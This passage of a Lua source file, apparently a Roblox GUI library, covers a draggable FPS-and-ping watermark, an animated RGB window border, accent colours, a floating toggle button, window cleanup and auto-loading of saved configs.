				fps = frames
				frames = 0
			end
		end)
		task.spawn(function()
			while alive and pill.Parent do
				local ping = 0
				pcall(function()
					ping = math.floor(lp:GetNetworkPing() * 1000 + 0.5)
				end)
				wtxt.Text = string.format("%d FPS  |  %d ms  |  %s  |  %s", fps, ping, lp and lp.Name or "?", placeName)
				task.wait(0.5)
			end
		end)
		local down, sm, sp = false, nil, nil
		pill.InputBegan:Connect(function(i)
			if isPress(i) then
				down, sm, sp = true, i.Position, pill.Position
			end
		end)
		conn(UIS.InputChanged:Connect(function(i)
			if down and isMove(i) then
				local d = i.Position - sm
				local cam = workspace.CurrentCamera
				local vp = cam and cam.ViewportSize or Vector2.new(1280, 720)
				local pw = pill.AbsoluteSize.X
				pill.Position = UDim2.new(
					sp.X.Scale,
					math.clamp(sp.X.Offset + d.X, -(vp.X - pw - 8), -8),
					sp.Y.Scale,
					math.clamp(sp.Y.Offset + d.Y, 8, vp.Y - 30)
				)
			end
		end))
		conn(UIS.InputEnded:Connect(function(i)
			if down and isPress(i) then
				down = false
			end
		end))
		cleanups[#cleanups + 1] = function()
			alive = false
			pcall(function()
				fpsConn:Disconnect()
			end)
		end
		local obj = {
			Frame = pill,
			Label = wtxt,
			Destroy = function()
				alive = false
				pcall(function()
					fpsConn:Disconnect()
				end)
				pill:Destroy()
			end,
		}
		W.Watermark = obj
		return obj
	end

	local rgbBorderConn = nil
	function W:SetRGBBorder(v)
		v = v == true
		if rgbBorder == v then
			return
		end
		rgbBorder = v
		rgbGrad.Enabled = v
		if rgbBorderConn then
			rgbBorderConn:Disconnect()
			rgbBorderConn = nil
		end
		if v then
			mstroke.Color = Color3.new(1, 1, 1)
			mstroke.Transparency = 0.1
			mstroke.Thickness = 2
			rgbBorderConn = RunService.RenderStepped:Connect(function()
				if not hidden then
					rgbGrad.Rotation = (os.clock() * 120) % 360
				end
			end)
		else
			mstroke.Color = T.Accent
			mstroke.Transparency = 0.55
			mstroke.Thickness = 1.4
		end
	end
	cleanups[#cleanups + 1] = function()
		if rgbBorderConn then
			rgbBorderConn:Disconnect()
			rgbBorderConn = nil
		end
	end

	function W:SetAccent(col)
		T.Accent = col
		for i = #accents, 1, -1 do
			local a = accents[i]
			if a[1] and a[1].Parent then
				a[1][a[2]] = col
			else
				table.remove(accents, i)
			end
		end
		for _, fn in ipairs(renders) do
			pcall(fn)
		end
		if W.ActiveTab then
			W.ActiveTab.Button.BackgroundColor3 = col
		end
		if rgbBorder then
			mstroke.Color = Color3.new(1, 1, 1)
		end
	end

	function W:Destroy()
		if cfg.AutoSaveConfig then
			local nm = type(cfg.AutoSaveConfig) == "string" and cfg.AutoSaveConfig or (cfg.AutoLoadConfig or "default")
			pcall(function()
				Mini:SaveConfig(nm)
			end)
		end
		for _, fn in ipairs(cleanups) do
			pcall(fn)
		end
		for _, c in ipairs(conns) do
			pcall(function() c:Disconnect() end)
		end
		for i, w in ipairs(Mini.Windows) do
			if w == W then
				table.remove(Mini.Windows, i)
				break
			end
		end
		Gui:Destroy()
	end

	CloseBtn.MouseButton1Click:Connect(function()
		W:Hide()
	end)

	MinBtn.MouseButton1Click:Connect(function()
		minimized = not minimized
		TabStrip.Visible = not minimized
		Pages.Visible = not minimized
		Tween(Main, { Size = UDim2.fromOffset(WIN_W, minimized and (CONTENT_Y - 2) or WIN_H) }, 0.22)
	end)

	conn(UIS.InputBegan:Connect(function(i, gpe)
		if not gpe and not keybindListening and i.KeyCode == toggleKey then
			W:Toggle()
		end
	end))

	-- bigger floating button
	do
		local btnSize = 48
		local fb = New("TextButton", {
			Position = UDim2.new(0, 12, 0.5, -btnSize / 2),
			Size = UDim2.fromOffset(btnSize, btnSize),
			Text = "",
			AutoButtonColor = false,
			BackgroundColor3 = T.Panel,
			BorderSizePixel = 0,
			ClipsDescendants = true,
			ZIndex = 200,
			Parent = Gui,
		}, { Corner(btnSize / 2) })
		local fs = New("UIStroke", {
			ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
			Thickness = 2.2,
			Parent = fb,
		})
		acc(fs, "Color")
		local fsrc = cfg.ButtonImage
		if fsrc == nil then
			fsrc = Mini.DefaultImage
		end
		if fsrc then
			local fi = New("ImageLabel", {
				Size = UDim2.fromScale(1, 1),
				BackgroundTransparency = 1,
				ScaleType = Enum.ScaleType.Crop,
				ZIndex = 201,
				Parent = fb,
			}, { Corner(btnSize / 2) })
			applyImage(fi, fsrc)
		else
			fb.Text = string.sub(cfg.Name or "L", 1, 1)
			fb.Font = Enum.Font.GothamBold
			fb.TextSize = 18
			fb.TextColor3 = T.Accent
		end
		local down, moved, sm, sp = false, false, nil, nil
		fb.InputBegan:Connect(function(i)
			if isPress(i) then
				down, moved, sm, sp = true, false, i.Position, fb.Position
			end
		end)
		conn(UIS.InputChanged:Connect(function(i)
			if down and isMove(i) then
				local d = i.Position - sm
				if d.Magnitude > 8 then
					moved = true
				end
				if moved then
					local cam = workspace.CurrentCamera
					local vp = cam and cam.ViewportSize or Vector2.new(1280, 720)
					fb.Position = UDim2.new(
						0,
						math.clamp(sp.X.Offset + d.X, 0, vp.X - btnSize),
						sp.Y.Scale,
						math.clamp(sp.Y.Offset + d.Y, -vp.Y * sp.Y.Scale, vp.Y * (1 - sp.Y.Scale) - btnSize)
					)
				end
			end
		end))
		conn(UIS.InputEnded:Connect(function(i)
			if down and isPress(i) then
				down = false
				if not moved then
					W:Toggle()
				end
			end
		end))
	end

	Mini.Windows[#Mini.Windows + 1] = W
	task.defer(function()
		W:Show()
		if cfg.RGBBorder ~= false then
			W:SetRGBBorder(true)
		end
	end)

	-- auto config + optional startup watermark
	if cfg.AutoLoadConfig then
		task.defer(function()
			local ok = Mini:LoadConfig(cfg.AutoLoadConfig)
			if ok then
				if Mini.Flags.Lumen_Rainbow then
					W:SetRainbow(true)
				end
				local kn = Mini.Flags.Lumen_ToggleKey
				local okk, kc = pcall(function()
					return kn and Enum.KeyCode[kn]
				end)
				if okk and kc then
					W:SetToggleKey(kc)
				end
				W:Notify({ Title = "Config loaded", Content = tostring(cfg.AutoLoadConfig), Type = "Success", Duration = 2 })
			end
		end)
	end
	if cfg.Watermark then
		task.defer(function()
			W:CreateWatermark()
		end)
	end

	return W
end

return Mini
